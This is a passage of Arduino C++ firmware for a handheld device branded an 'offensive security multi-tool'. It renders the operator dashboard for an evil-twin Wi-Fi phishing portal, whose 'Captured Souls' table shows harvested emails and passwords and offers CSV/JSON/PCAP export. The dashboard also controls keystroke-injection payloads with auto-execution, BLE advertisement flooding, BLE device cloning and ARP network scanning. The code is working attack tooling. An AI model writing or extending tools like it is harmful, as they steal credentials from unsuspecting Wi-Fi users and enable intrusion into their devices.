    "<div class=\"bsep\"></div>"

    "<div class=\"bar\">"
    "<a class=\"btn primary\" href=\"/admin\">&#8635; Refresh</a>"
    "<a class=\"btn\" href=\"/settings\">&#9881; Config</a>"
    "<a class=\"btn\" href=\"/export.csv\">&#128190; CSV</a>"
    "<a class=\"btn\" href=\"/export.json\">&#128190; JSON</a>"
    "<a class=\"btn\" href=\"/capture.pcap\">&#128190; PCAP</a>"
    "<a class=\"btn\" href=\"/files\">&#128193; Files</a>"
    "<a class=\"btn\" href=\"/ota\">&#128268; OTA</a>"
    "<a class=\"btn danger\" href=\"/clear\" onclick=\"return confirm('&#9760; Purge all captured souls?')\">&#128165; Purge</a>"
    "</div>"

    "<div class=\"bsep\"></div>"

    "<div class=\"grid\">"

    "<div class=\"card\">"
    "<h2>&#127866; Evil Portal</h2>"
    "<div class=\"row\"><span class=\"l\">Status</span><span class=\"r " + String(portalStarted ? "on" : "off") + "\">" + String(portalStarted ? "&#9760; HUNTING" : "DORMANT") + "</span></div>"
    "<div class=\"row\"><span class=\"l\">Lure SSID</span><span class=\"r\">" + attrEsc(twinActive ? twinSSID : cfgSsid) + "</span></div>"
    + String(twinActive ? "<div class=\"row\"><span class=\"l\">Evil Twin</span><span class=\"r on\">ch" + String((int)twinChannel) + "</span></div>" : "") +
    "<div class=\"row\"><span class=\"l\">Channel</span><span class=\"r\">" + String(WiFi.channel()) + "</span></div>"
    "<div class=\"row\"><span class=\"l\">AP MAC</span><span class=\"r\">" + WiFi.softAPmacAddress() + "</span></div>"
    "<div class=\"row\"><span class=\"l\">Gateway</span><span class=\"r\">" + APIP.toString() + "</span></div>"
    "<div class=\"row\"><span class=\"l\">Unique souls</span><span class=\"r\">" + String(uniqueEmails()) + "</span></div>"
    "<div class=\"row\"><span class=\"l\">Buffer</span><span class=\"r\">" + String(storedCount) + "/" + String(MAX_CAPTURES) + "</span></div>"
    "</div>"

    "<div class=\"card\">"
    "<h2>&#128038; WiFi Duck</h2>"
    "<div class=\"row\"><span class=\"l\">Status</span><span class=\"r " + String(duckUp ? "on" : "off") + "\">" + String(duckUp ? "&#128165; INJECTING" : "DORMANT") + "</span></div>"
    "<div class=\"row\"><span class=\"l\">Payload</span><span class=\"r " + String(duckBusy ? "warn" : "") + "\">" + (duckBusy ? "EXECUTING " + String(duckLinesDone) + "/" + String(duckLinesTotal) : "Idle") + "</span></div>"
    "<div class=\"row\"><span class=\"l\">Duck SSID</span><span class=\"r\">" + attrEsc(duckSsid) + "</span></div>"
    "<div class=\"row\"><span class=\"l\">BLE Duck</span><span class=\"r\">" + String(duckBle ? "ON" : "OFF") + "</span></div>"
    "<div class=\"row\"><span class=\"l\">Payloads saved</span><span class=\"r\">" + String(duckSlotCount) + "</span></div>"
    "<div class=\"row\"><span class=\"l\">Auto-exec</span><span class=\"r\">" + String(duckAutorun ? "ON" : "OFF") + "</span></div>"
    "</div>"

    "<div class=\"card\">"
    "<h2>&#128225; BLE Spam</h2>"
    "<div class=\"row\"><span class=\"l\">Status</span><span class=\"r " + String(spamActive ? "on" : "off") + "\">" + String(spamActive ? "&#128165; FLOODING" : "DORMANT") + "</span></div>"
    "<div class=\"row\"><span class=\"l\">Mode</span><span class=\"r\">" + String(SPAM_MODE_NAMES[spamMode]) + "</span></div>"
    "<div class=\"row\"><span class=\"l\">Adverts sent</span><span class=\"r\">" + String(spamCount) + "</span></div>"
    "<div class=\"row\"><span class=\"l\">BLE devices seen</span><span class=\"r\">" + String(bleCount) + "</span></div>"
    "<p style=\"color:var(--mut);font-size:10px;margin:8px 0 0;letter-spacing:.5px\">&#9760; Recon &gt; BLE Spam</p>"
    "</div>"

    "<div class=\"card\">"
    "<h2>&#128126; BLE GATT Clone</h2>"
    "<div class=\"row\"><span class=\"l\">Status</span><span class=\"r " + String(cloneAdvertising ? "on" : "off") + "\">" + String(cloneAdvertising ? "&#128126; MIMICKING" : "DORMANT") + "</span></div>"
    + String(cloneProfile.valid ?
      "<div class=\"row\"><span class=\"l\">Target</span><span class=\"r\">" + (cloneProfile.name.length() ? attrEsc(cloneProfile.name) : cloneProfile.addr) + "</span></div>"
      "<div class=\"row\"><span class=\"l\">Services</span><span class=\"r\">" + String(cloneProfile.svcCount) + "</span></div>"
      : "<div class=\"row\"><span class=\"l\">Profile</span><span class=\"r off\">None</span></div>") +
    "<p style=\"color:var(--mut);font-size:10px;margin:8px 0 0;letter-spacing:.5px\">&#9760; Recon &gt; BLE Clone</p>"
    "</div>"

    "<div class=\"card\">"
    "<h2>&#127760; Network Scanner</h2>"
    "<div class=\"row\"><span class=\"l\">STA Uplink</span><span class=\"r " + String(staConnected ? "on" : "off") + "\">" + String(staConnected ? "Connected" : "Disconnected") + "</span></div>"
    "<div class=\"row\"><span class=\"l\">Devices found</span><span class=\"r\">" + String(netDevCount) + "</span></div>"
    + String(staConnected ?
      "<div style=\"margin:8px 0 0\"><a class=\"btn sm\" onclick=\"doScan()\" href=\"#\" id=\"sb\">&#128270; Scan network</a></div>"
      "<div id=\"nlog\" style=\"display:none\"></div>"
      : "<p style=\"color:var(--mut);font-size:10px;margin:8px 0 0;letter-spacing:.5px\">Enable STA uplink in Config to scan</p>") +
    "</div>"

    "<div class=\"card\">"
    "<h2>&#9881; System</h2>"
    "<div class=\"row\"><span class=\"l\">Board</span><span class=\"r\">M5StickS3</span></div>"
    "<div class=\"row\"><span class=\"l\">Flash</span><span class=\"r\">" + fsStr + "</span></div>"
    "<div class=\"row\"><span class=\"l\">MAC Randomizer</span><span class=\"r " + String(macRandomize ? "on" : "off") + "\">" + String(macRandomize ? "ON" : "OFF") + "</span></div>"
    "<div class=\"row\"><span class=\"l\">Webhook</span><span class=\"r " + String(webhookOn ? "on" : "off") + "\">" + String(webhookOn ? "ON" : "OFF") + "</span></div>"
    "<div class=\"row\"><span class=\"l\">Auth</span><span class=\"r\">" + String(authOn ? "ON" : "OFF") + "</span></div>"
    "<div class=\"row\"><span class=\"l\">Template</span><span class=\"r\">" + String(PORTAL_TPL_NAMES[portalTemplate]) + "</span></div>"
    "<div class=\"row\"><span class=\"l\">Sound</span><span class=\"r\">" + String(soundOn ? "ON" : "OFF") + "</span></div>"
    "<div class=\"row\"><span class=\"l\">Volume</span><span class=\"r\">" + String(spkVol) + "%</span></div>"
    "</div>"

    "</div>"

    "<div class=\"bsep\"></div>"

    "<div class=\"card\" style=\"margin-top:0\">"
    "<h2>&#128128; Captured Souls</h2>"
    + capBody +
    "<p class=\"note\">&#9760; Newest " + String(MAX_CAPTURES) + " souls in RAM. Full history on flash &mdash; download via CSV/JSON." +
    String(autoRefresh > 0 ? " Auto-refresh " + String(autoRefresh) + "s." : "") + "</p>"
    "</div>"

    "<div class=\"blood-pool\"></div>"
    "<div class=\"footer\">&#9760; vexzord &#9760;</div>"

    "<script>"
    "var _lCtx=null,_lBuf=null;"
    "function _buildLaugh(){"
    "if(_lBuf)return;"
    "_lCtx=new(window.AudioContext||window.webkitAudioContext)();"
    "var SR=_lCtx.sampleRate,NS=7,sD=.16,gD=.06,sF=300,eF=165;"
    "var tot=Math.ceil(SR*NS*(sD+gD))+8;"
    "_lBuf=_lCtx.createBuffer(1,tot,SR);"
    "var d=_lBuf.getChannelData(0),idx=0,rng=0x1234abcd;"
    "var sN=Math.floor(SR*sD),gN=Math.floor(SR*gD),P=Math.PI*2;"
    "for(var s=0;s<NS;s++){"
    "var f0=sF+(eF-sF)*(s/6),p1=0,p2=0,p3=0;"
    "for(var n=0;n<sN&&idx<tot;n++,idx++){"
    "var t=n/sN,env=Math.exp(-4.2*t)*(t<.03?t/.03:1);"
    "var vib=1+.02*Math.sin(P*6*n/SR);"
    "var ff=f0*(1-.12*t)*vib;"
    "p1+=P*ff/SR;p2+=P*ff*2/SR;p3+=P*ff*3/SR;"
    "var v=(Math.sin(p1)+.5*Math.sin(p2)+.25*Math.sin(p3))/1.75;"
    "rng=(rng*1664525+1013904223)>>>0;"
    "var ns=((rng>>>16)-32768)/32768;"
    "d[idx]=env*(.9*v+.1*ns)*.275;}"
    "for(var n=0;n<gN&&idx<tot;n++,idx++)d[idx]=0;}}"
    "function skullLaugh(){"
    "var s=document.getElementById('sk');"
    "if(s.classList.contains('laughing'))return;"
    "s.classList.add('laughing');"
    "setTimeout(function(){s.classList.remove('laughing')},1600);"
    "_buildLaugh();"
    "if(_lCtx.state==='suspended')_lCtx.resume();"
    "var src=_lCtx.createBufferSource();"
    "src.buffer=_lBuf;src.connect(_lCtx.destination);src.start(0);}"
    "setTimeout(function(){skullLaugh()},18000+Math.random()*12000);"
    "function doScan(){"
    "var b=document.getElementById('sb'),l=document.getElementById('nlog');"
    "b.textContent='Scanning...';"
    "l.style.display='block';l.innerHTML='&#128165; Sending ARP probes...';"
    "fetch('/api/netscan').then(r=>r.json()).then(d=>{"
    "if(!d.ok){l.innerHTML='Error: '+d.err;b.textContent='Scan network';return;}"
    "var h='<table class=ntbl><tr><td><b>IP</b></td><td><b>MAC</b></td><td><b>Vendor</b></td></tr>';"
    "d.devs.forEach(x=>{h+='<tr><td>'+x.ip+'</td><td>'+x.mac+'</td><td>'+x.vendor+'</td></tr>';});"
    "h+='</table>';l.innerHTML='&#128128; '+d.count+' devices found<br>'+h;"
    "b.textContent='Scan network';"
    "}).catch(e=>{l.innerHTML='Fetch error';b.textContent='Scan network';});"
    "return false;}"
    "</script>"

    "</div></body></html>";
}

// -------- Full Dashboard (tabbed, replaces creds() on /admin) --------

String dashboardPage() {
  int clients = WiFi.softAPgetStationNum();
  int bat = getBatteryPct();
  size_t fsUsed = LittleFS.usedBytes();
  size_t fsTot  = LittleFS.totalBytes();
  int fsPct  = fsTot ? (int)(100UL * fsUsed / fsTot) : 0;
  String fsStr = fsTot ? String((unsigned long)(fsUsed/1024)) + "/" + String((unsigned long)(fsTot/1024)) + "K" : "n/a";

  String capBody;
  if (storedCount == 0) {
    capBody = "<div class=\"empty\">&#128128; No souls captured yet. Deploy your portal.</div>";
  } else {
    String rows;
    for (int i = 0; i < storedCount; i++) {
      Capture &c = captures[capIdx(i)];
      rows += "<tr><td class=\"idx\">" + String(storedCount - i) + "</td><td>" + attrEsc(c.email) + "</td><td class=\"pass\"><code>" + attrEsc(c.pass) + "</code></td><td class=\"time\">" + fmtUptime(c.ts) + "</td></tr>";
    }
    capBody = "<input id=\"f\" class=\"filter\" placeholder=\"&#128269; Filter captured souls...\" oninput=\"flt()\">"
              "<p class=\"note\" id=\"fcount\"></p>"
              "<table id=\"ct\"><thead><tr><th class=\"idx\">#</th><th>Identity</th><th>Secret</th>"
              "<th class=\"time\">Captured</th></tr></thead><tbody>" + rows + "</tbody></table>"
              "<div class=\"empty\" id=\"fnone\" style=\"display:none\">No souls match that filter.</div>"
              "<div id=\"pager\" style=\"display:flex;gap:8px;align-items:center;margin-top:8px;flex-wrap:wrap\">"
              "<button class=\"btn sm\" id=\"pprev\" onclick=\"capGo(-1)\">&#171; Prev</button>"
              "<span id=\"plabel\" class=\"note\"></span>"
              "<button class=\"btn sm\" id=\"pnext\" onclick=\"capGo(1)\">Next &#187;</button>"
              "<label class=\"note\">Per page <select id=\"psize\" onchange=\"capSizeSet(this.value)\" style=\"padding:4px;border-radius:6px\">"
              "<option value=\"10\">10</option><option value=\"25\">25</option><option value=\"50\">50</option><option value=\"9999\">All</option>"
              "</select></label></div>";
  }

  String css =
    ":root{--bg:#080304;--card:#110a0b;--line:#3a1c1e;--txt:#ddd5d5;--mut:#8a7070;--blood:#960a0c;--eye:#ff2420;--ok:#30a36c;--danger:#e5484d}"
    "@keyframes drip{0%{height:0;opacity:.9}60%{height:28px;opacity:.8}100%{height:35px;opacity:0}}"
    "@keyframes pulse{0%,100%{opacity:1;text-shadow:0 0 8px #ff2420}50%{opacity:.6;text-shadow:0 0 2px #ff2420}}"
    "@keyframes heartbeat{0%,100%{transform:scale(1)}15%{transform:scale(1.08)}30%{transform:scale(1)}45%{transform:scale(1.12)}70%{transform:scale(1)}}"
    "@keyframes glitch{0%{text-shadow:2px 0 #ff2420,-2px 0 #3a0607}25%{text-shadow:-1px -1px #ff2420,1px 1px #460808}50%{text-shadow:1px 1px #ff2420,-1px 0 #3a0607}100%{text-shadow:0 0 10px #ff2420,0 0 30px rgba(150,10,12,.6)}}"
    "@keyframes fadeUp{0%{opacity:0;transform:translateY(12px)}100%{opacity:1;transform:translateY(0)}}"
    "@keyframes bloodFill{0%{width:0}100%{width:100%}}"
    "@keyframes bl{to{opacity:.25}}"
    "@keyframes flicker{0%,100%{opacity:1}92%{opacity:1}93%{opacity:.15}94%{opacity:.9}95%{opacity:.2}96%{opacity:1}}"
    "*{box-sizing:border-box;margin:0;padding:0}"
    "body{background:var(--bg);color:var(--txt);font-family:'Courier New',Consolas,monospace;line-height:1.5;min-height:100vh;"
    "background-image:radial-gradient(ellipse at 50% 0%,rgba(150,10,12,.1) 0%,transparent 50%)}"
    ".top{background:linear-gradient(180deg,#0d0203,#1a0304 20%,#3a0607 50%,#6e0a0a 80%,#960a0c);padding:24px 20px 18px;"
    "text-align:center;border-bottom:4px solid #960a0c;position:relative;overflow:visible}"
    ".top::after{content:'';position:absolute;left:0;right:0;top:100%;height:22px;z-index:5;"
    "background:radial-gradient(8px 20px at 10px 0,#9e0f0f 58%,transparent 60%) repeat-x;background-size:38px 22px;"
    "filter:drop-shadow(0 4px 8px rgba(150,10,12,.7))}"
    ".top::before{content:'';position:absolute;left:0;right:0;bottom:0;height:1px;"
    "background:linear-gradient(90deg,transparent,#ff2420,transparent);box-shadow:0 0 12px #ff2420}"
    ".top h1{font-size:30px;letter-spacing:10px;font-weight:900;text-transform:uppercase;"
    "animation:glitch 3s infinite;color:#ff2420;"
    "text-shadow:0 0 10px #ff2420,0 0 30px rgba(150,10,12,.8),0 2px 0 #3a0607;margin:0}"
    ".skull{font-size:24px;margin-bottom:4px;animation:heartbeat 2s infinite;display:inline-block}"
    ".top p{margin:6px 0 0;color:#6a4040;font-size:10px;letter-spacing:4px;text-transform:uppercase}"
    ".top .omen{margin:8px 0 0;color:#c98a8a;font-size:11px;letter-spacing:1px;text-transform:none;font-style:italic;text-shadow:0 0 8px rgba(255,36,32,.35)}"
    ".drips{position:absolute;left:0;right:0;top:100%;height:60px;z-index:4;pointer-events:none}"
    ".drip{position:absolute;top:20px;width:3px;background:linear-gradient(180deg,#b11212,#6e0a0a 60%,#3a0607);"
    "border-radius:0 0 50% 50%;animation:drip 4s ease-in infinite}"
    ".drip:nth-child(1){left:7%;animation-duration:3.5s}"
    ".drip:nth-child(2){left:18%;animation-delay:1.4s;animation-duration:4.2s}"
    ".drip:nth-child(3){left:35%;animation-delay:.5s;animation-duration:3.8s}"
    ".drip:nth-child(4){left:48%;animation-delay:2.2s}"
    ".drip:nth-child(5){left:62%;animation-delay:.8s;animation-duration:3.3s}"
    ".drip:nth-child(6){left:75%;animation-delay:1.9s;animation-duration:5s}"
    ".drip:nth-child(7){left:88%;animation-delay:2.6s;animation-duration:3.7s}"
    ".wrap{max-width:960px;margin:0 auto;padding:34px 16px 16px}"
    ".grid{display:grid;grid-template-columns:1fr 1fr;gap:14px;margin:0 0 16px}"
    "@media(max-width:700px){.grid{grid-template-columns:1fr}}"
    ".stats{display:flex;gap:10px;flex-wrap:wrap;margin:0 0 20px}"
    ".tile{flex:1;min-width:85px;background:var(--card);border:1px solid var(--line);border-left:3px solid var(--blood);"
    "border-radius:2px 10px 10px 2px;padding:10px 12px;text-align:center;animation:fadeUp .6s ease-out both;"
    "box-shadow:inset 0 0 20px rgba(0,0,0,.3)}"
    ".tile .k{color:var(--mut);font-size:9px;text-transform:uppercase;letter-spacing:2px;font-weight:700}"
    ".tile .v{font-size:20px;font-weight:700;margin:2px 0 0;color:var(--txt)}"
    ".tile .v.accent{color:#ff2420;text-shadow:0 0 8px rgba(255,36,32,.5);animation:pulse 2s infinite}"
    ".prog{height:4px;background:#1a0a0b;border-radius:2px;margin:6px 0 0;overflow:hidden}"
    ".prog .fill{height:100%;border-radius:2px;transition:width .5s}"
    ".fg{background:var(--ok)}.fy{background:#ffa94d}.fr{background:var(--danger)}.fb{background:var(--blood)}"
    ".tabs input[type=radio]{display:none}"
    ".tn{display:flex;gap:0;margin:0 0 16px;border-bottom:2px solid var(--line)}"
    ".tn label{padding:10px 16px;font-size:11px;text-transform:uppercase;letter-spacing:2px;color:var(--mut);"
    "cursor:pointer;border-bottom:2px solid transparent;margin-bottom:-2px;transition:all .2s;font-weight:700}"
    ".tn label:hover{color:var(--txt)}"
    "#t1:checked~.tn .l1,#t2:checked~.tn .l2,#t3:checked~.tn .l3,#t4:checked~.tn .l4{"
    "color:#ff2420;border-bottom-color:#ff2420;text-shadow:0 0 8px rgba(255,36,32,.3)}"
    ".panel{display:none}"
    "#t1:checked~.pnl .p1,#t2:checked~.pnl .p2,#t3:checked~.pnl .p3,#t4:checked~.pnl .p4{display:block}"
    ".card{background:var(--card);border:1px solid var(--line);border-left:3px solid var(--blood);"
    "border-radius:2px 12px 12px 2px;padding:14px 16px;position:relative;"
    "box-shadow:inset 0 0 30px rgba(0,0,0,.4),0 2px 12px rgba(0,0,0,.5);animation:fadeUp .5s ease-out both;"
    "transition:border-color .3s,box-shadow .3s}"
    ".card:hover{border-color:var(--eye);box-shadow:inset 0 0 30px rgba(0,0,0,.4),0 0 18px rgba(150,10,12,.35)}"
    ".card::before{content:'';position:absolute;top:0;left:3px;right:0;height:1px;"
    "background:linear-gradient(90deg,var(--blood),transparent 70%)}"
    ".card h2{margin:0 0 10px;font-size:12px;text-transform:uppercase;letter-spacing:2.5px;"
    "color:#ff8a8a;border-bottom:1px solid var(--line);padding:0 0 8px;"
    "text-shadow:0 0 8px rgba(255,36,32,.3);display:flex;justify-content:space-between;align-items:center}"
    ".row{display:flex;justify-content:space-between;padding:4px 0;font-size:12px;"
    "border-bottom:1px solid rgba(58,28,30,.25)}.row:last-child{border-bottom:none}"
    ".row .l{color:var(--mut)}.row .r{font-weight:700}"
    ".on{color:#30a36c;text-shadow:0 0 6px rgba(48,163,108,.4)}"
    ".off{color:#ff6b6b}.warn{color:#ffa94d;animation:flicker 4s infinite}"
    ".badge{display:inline-block;padding:2px 8px;border-radius:10px;font-size:9px;"
    "text-transform:uppercase;letter-spacing:1px;font-weight:700}"
    ".b-on{background:rgba(48,163,108,.15);border:1px solid var(--ok);color:#8ff0c4}"
    ".b-off{background:rgba(90,60,60,.15);border:1px solid var(--line);color:var(--mut)}"
    ".b-data{background:rgba(255,36,32,.15);border:1px solid var(--eye);color:#ff8a8a;animation:pulse 2s infinite}"
    ".bsep{height:3px;margin:16px 0;background:linear-gradient(90deg,transparent,var(--blood) 15%,var(--eye) 50%,"
    "var(--blood) 85%,transparent);border-radius:2px;box-shadow:0 0 10px rgba(150,10,12,.5);opacity:.5}"
    ".bar{display:flex;gap:8px;flex-wrap:wrap;margin:8px 0 16px}"
    ".btn{display:inline-block;padding:8px 14px;border-radius:4px;border:1px solid var(--line);"
    "background:var(--card);color:var(--txt);text-decoration:none;font-size:11px;font-family:inherit;"
    "cursor:pointer;letter-spacing:.8px;text-transform:uppercase;transition:all .2s}"
    ".btn:hover{border-color:var(--eye);box-shadow:0 0 12px rgba(150,10,12,.4);color:#ff8a8a}"
    ".btn.primary{background:linear-gradient(135deg,#4a0606,#960a0c);border-color:#b11212;color:#fff;"
    "text-shadow:0 0 4px rgba(255,36,32,.5)}"
    ".btn.primary:hover{background:linear-gradient(135deg,#6e0a0a,#b11212);box-shadow:0 0 18px rgba(150,10,12,.6)}"
    ".btn.danger{border-color:var(--blood);color:#ff6b6b;background:rgba(150,10,12,.08)}"
    ".btn.danger:hover{background:var(--blood);color:#fff}"
    ".btn.sm{padding:5px 10px;font-size:10px}"
    ".btn.stop{border-color:var(--danger);color:#ff9a9d}"
    ".btn.stop:hover{background:var(--danger);color:#fff}"
    ".btn:disabled{opacity:.35;cursor:default}"
    "table{width:100%;border-collapse:collapse;background:var(--card);border:1px solid var(--line);"
    "border-radius:6px;overflow:hidden}"
    "thead th{background:#0a0304;color:#ff8a8a;text-align:left;font-size:10px;text-transform:uppercase;"
    "letter-spacing:1.5px;padding:10px 12px;border-bottom:2px solid var(--blood)}"
    "tbody td{padding:9px 12px;border-bottom:1px solid rgba(58,28,30,.3);font-size:12px}"
    "tbody tr:last-child td{border-bottom:none}"
    "tbody tr:nth-child(even){background:rgba(150,10,12,.03)}tbody tr:hover{background:rgba(150,10,12,.08)}"
    ".idx{color:var(--mut);width:36px}"
    ".pass code{background:#0a0304;border:1px solid #3a1c1e;border-radius:3px;padding:2px 6px;"
    "color:#7ee2b8;font-family:inherit;font-size:11px}"
    ".time{color:var(--mut);white-space:nowrap}"
    ".empty{background:var(--card);border:1px dashed var(--line);border-radius:6px;padding:30px 20px;"
    "text-align:center;color:var(--mut);font-size:12px}"
    ".note{color:var(--mut);font-size:10px;margin:10px 0 0;text-align:center}"
    ".filter{width:100%;padding:8px 12px;margin:0 0 10px;border-radius:4px;border:1px solid var(--line);"
    "background:#0a0304;color:var(--txt);font-size:12px;font-family:inherit}"
    ".filter:focus{outline:none;border-color:var(--blood);box-shadow:0 0 10px rgba(150,10,12,.4)}"
    "textarea{width:100%;min-height:140px;padding:10px;border-radius:6px;border:1px solid var(--line);"
    "background:#0a0304;color:#e9e2e2;font-family:ui-monospace,Menlo,Consolas,monospace;font-size:12px;"
    "line-height:1.4;resize:vertical}"
    "select,input[type=text]{padding:8px 11px;border-radius:6px;border:1px solid var(--line);"
    "background:#0a0304;color:var(--txt);font-size:12px}input[type=text]{flex:1;min-width:120px}"
    ".st{display:inline-flex;align-items:center;gap:6px;font-size:12px;color:var(--mut)}"
    ".dot{width:8px;height:8px;border-radius:50%;background:var(--ok)}"
    ".dot.run{background:var(--danger);animation:bl .6s steps(2) infinite}"
    ".rgrid{display:grid;grid-template-columns:repeat(auto-fill,minmax(190px,1fr));gap:12px}"
    ".rt{background:var(--card);border:1px solid var(--line);border-radius:8px;padding:12px 14px;"
    "transition:all .2s;overflow:hidden}"
    ".rt:hover{border-color:var(--eye);box-shadow:0 0 12px rgba(150,10,12,.3)}"
    ".rt .rn{font-size:11px;font-weight:700;text-transform:uppercase;letter-spacing:1px;color:#ff8a8a;"
    "margin:0 0 4px;display:flex;justify-content:space-between;align-items:center}"
    ".rt .rv{font-size:18px;font-weight:700;color:var(--txt);margin:4px 0 0}"
    ".rt .rd{font-size:10px;color:var(--mut)}"
    ".rt.act{border-left:3px solid var(--ok)}.rt.act .rn{color:#8ff0c4}"
    ".rt.has{border-left:3px solid var(--blood)}"
    "#nlog{max-height:200px;overflow-y:auto;font-size:11px;background:#0a0304;"
    "border:1px solid var(--line);border-radius:4px;padding:8px;margin:6px 0 0;color:var(--mut)}"
    ".ntbl{width:100%;font-size:11px;border-collapse:collapse}"
    ".ntbl td{padding:3px 6px;border-bottom:1px solid rgba(58,28,30,.3)}"
    ".blood-pool{height:4px;margin:24px 0 8px;background:linear-gradient(90deg,transparent 5%,#4a0606 15%,"
    "#960a0c 50%,#4a0606 85%,transparent 95%);border-radius:50%;box-shadow:0 0 12px rgba(150,10,12,.5);"
    "animation:bloodFill 2s ease-out}"
    ".footer{text-align:center;padding:8px 0 16px;color:#3a1c1e;font-size:9px;letter-spacing:3px;text-transform:uppercase}"
    "::-webkit-scrollbar{width:5px}::-webkit-scrollbar-track{background:var(--bg)}"
    "::-webkit-scrollbar-thumb{background:#3a1c1e;border-radius:3px}::-webkit-scrollbar-thumb:hover{background:var(--blood)}"
    "@media (prefers-reduced-motion:reduce){*{animation:none!important;transition:none!important;scroll-behavior:auto!important}}";

  String h;
  h.reserve(20480);

  h += "<!DOCTYPE html><html lang=\"en\"><head><meta charset=\"UTF-8\">"
       "<meta name=\"viewport\" content=\"width=device-width,initial-scale=1.0\">"
       "<title>VEXZORD</title><style>";
  h += css;
  h += "</style></head><body>";

  h += "<div class=\"top\"><div class=\"skull\">&#128128;</div>"
       "<h1>VEXZORD</h1><p>&#9760; offensive security multi-tool &#9760;</p>"
       "<p class=\"omen\">&ldquo;" + String(skullMoodPhrase()) + "&rdquo;</p>"
       "<div class=\"drips\"><div class=\"drip\"></div><div class=\"drip\"></div>"
       "<div class=\"drip\"></div><div class=\"drip\"></div><div class=\"drip\"></div>"
       "<div class=\"drip\"></div><div class=\"drip\"></div></div></div>";

  h += "<div class=\"wrap\">";

  // ---- Stats tiles ----
  String batCls = bat < 20 ? "fr" : (bat < 50 ? "fy" : "fg");
  String fsCls  = fsPct > 90 ? "fr" : (fsPct > 70 ? "fy" : "fb");
  h += "<div class=\"stats\">";
  h += "<div class=\"tile\"><div class=\"k\">&#128128; Souls</div><div id=\"sv\" class=\"v accent\">" + String(capcount) + "</div></div>";
  h += "<div class=\"tile\"><div class=\"k\">&#9876; Stored</div><div id=\"ss\" class=\"v\">" + String(storedCount) + "/" + String(MAX_CAPTURES) + "</div></div>";
  h += "<div class=\"tile\"><div class=\"k\">&#128065; Clients</div><div id=\"sc\" class=\"v\">" + String(clients) + "</div></div>";
  h += "<div class=\"tile\"><div class=\"k\">&#9889; Battery</div><div id=\"sb2\" class=\"v" + String(bat < 20 ? " off" : "") + "\">" + String(bat) + "%</div>"
       "<div class=\"prog\"><div class=\"fill " + batCls + "\" style=\"width:" + String(bat) + "%\"></div></div></div>";
  h += "<div class=\"tile\"><div class=\"k\">&#9201; Uptime</div><div id=\"su\" class=\"v\">" + fmtUptime(millis()) + "</div></div>";
  h += "<div class=\"tile\"><div class=\"k\">&#129504; Heap</div><div id=\"sh\" class=\"v\">" + String(ESP.getFreeHeap() / 1024) + "K</div></div>";
  h += "<div class=\"tile\"><div class=\"k\">&#128190; Flash</div><div id=\"sf\" class=\"v\">" + fsStr + "</div>"
       "<div class=\"prog\"><div class=\"fill " + fsCls + "\" style=\"width:" + String(fsPct) + "%\"></div></div></div>";
  h += "<div class=\"tile\"><div class=\"k\">&#128225; Channel</div><div id=\"sch\" class=\"v\">" + String(WiFi.channel()) + "</div></div>";
  h += "</div>";

  // ---- Tabs ----
  h += "<div class=\"tabs\">"
       "<input type=\"radio\" name=\"tab\" id=\"t1\" checked>"
       "<input type=\"radio\" name=\"tab\" id=\"t2\">"
       "<input type=\"radio\" name=\"tab\" id=\"t3\">"
       "<input type=\"radio\" name=\"tab\" id=\"t4\">"
       "<div class=\"tn\">"
       "<label for=\"t1\" class=\"l1\">&#9760; Overview</label>"
       "<label for=\"t2\" class=\"l2\">&#128128; Souls (" + String(capcount) + ")</label>"
       "<label for=\"t3\" class=\"l3\">&#128038; Duck</label>"
       "<label for=\"t4\" class=\"l4\">&#128225; Recon</label>"
       "</div><div class=\"pnl\">";

  // ==== TAB 1: OVERVIEW ====
  h += "<div class=\"panel p1\">";
  h += "<div class=\"bar\">"
       "<a class=\"btn\" href=\"/settings\">&#9881; Config</a>"
       "<a class=\"btn\" href=\"/files\">&#128193; Files</a>"
       "<a class=\"btn\" href=\"/ota\">&#128268; OTA</a>"
       "</div>";
  h += "<div class=\"grid\">";

  // Evil Portal
  h += "<div class=\"card\"><h2>&#127866; Evil Portal <span class=\"badge ";
  h += portalStarted ? "b-on\">&#9760; Hunting" : "b-off\">Dormant";
  h += "</span></h2>";
  h += "<div class=\"row\"><span class=\"l\">Lure SSID</span><span class=\"r\">" + attrEsc(twinActive ? twinSSID : cfgSsid) + "</span></div>";
  if (twinActive) h += "<div class=\"row\"><span class=\"l\">Evil Twin</span><span class=\"r on\">ch" + String((int)twinChannel) + "</span></div>";
  h += "<div class=\"row\"><span class=\"l\">Channel</span><span class=\"r\">" + String(WiFi.channel()) + "</span></div>";
  h += "<div class=\"row\"><span class=\"l\">Gateway</span><span class=\"r\">" + APIP.toString() + "</span></div>";
  h += "<div class=\"row\"><span class=\"l\">AP MAC</span><span class=\"r\">" + WiFi.softAPmacAddress() + "</span></div>";
  h += "<div class=\"row\"><span class=\"l\">Unique souls</span><span class=\"r\">" + String(uniqueEmails()) + "</span></div>";
  h += "<div class=\"row\"><span class=\"l\">Buffer</span><span class=\"r\">" + String(storedCount) + "/" + String(MAX_CAPTURES) + "</span></div>";
  h += "</div>";

  // WiFi Duck
  h += "<div class=\"card\"><h2>&#128038; WiFi Duck <span class=\"badge ";
  h += duckUp ? "b-on\">Active" : "b-off\">Dormant";
  h += "</span></h2>";
  h += "<div class=\"row\"><span class=\"l\">Payload</span><span class=\"r " + String(duckBusy ? "warn" : "") + "\">" + (duckBusy ? "EXEC " + String(duckLinesDone) + "/" + String(duckLinesTotal) : String("Idle")) + "</span></div>";
  h += "<div class=\"row\"><span class=\"l\">Duck SSID</span><span class=\"r\">" + attrEsc(duckSsid) + "</span></div>";
  h += "<div class=\"row\"><span class=\"l\">BLE Duck</span><span class=\"r\">" + String(duckBle ? "ON" : "OFF") + "</span></div>";
  h += "<div class=\"row\"><span class=\"l\">Payloads</span><span class=\"r\">" + String(duckSlotCount) + "</span></div>";
  h += "<div class=\"row\"><span class=\"l\">Auto-exec</span><span class=\"r\">" + String(duckAutorun ? "ON" : "OFF") + "</span></div>";
  h += "</div>";

  // BLE Arsenal
  h += "<div class=\"card\"><h2>&#128225; BLE Arsenal</h2>";
  h += "<div class=\"row\"><span class=\"l\">BLE Spam</span><span class=\"r " + String(spamActive ? "on" : "off") + "\">" + String(spamActive ? "Flooding" : "Off") + "</span></div>";
  if (spamActive) {
    h += "<div class=\"row\"><span class=\"l\">Mode</span><span class=\"r\">" + String(SPAM_MODE_NAMES[spamMode]) + "</span></div>";
    h += "<div class=\"row\"><span class=\"l\">Adverts</span><span class=\"r\">" + String(spamCount) + "</span></div>";
  }
